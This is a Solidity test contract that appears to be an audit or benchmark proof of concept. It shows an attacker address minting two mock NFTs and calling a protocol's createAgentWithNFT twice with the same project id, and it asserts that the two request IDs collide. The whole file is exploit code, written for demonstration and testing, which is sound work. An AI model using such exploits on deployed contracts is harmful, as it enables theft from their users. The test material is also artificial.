// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);

        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        bytes32 pid = keccak256("dup-project-nft");
        string memory prop = "base64Proposal";
        string memory url1 = "https://server-a";
        string memory url2 = "https://server-b";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, address(0), url1, 1);
        bytes32 req2 = blueprint.createAgentWithNFT(pid, prop, address(0), url2, 2);
        vm.stopPrank();

        // If the duplicate request succeeds, the requestID must collide despite
        // different serverURLs and two consumed NFT tokenIds.
        assertEq(req1, req2, "requestID did not collide");
    }
}
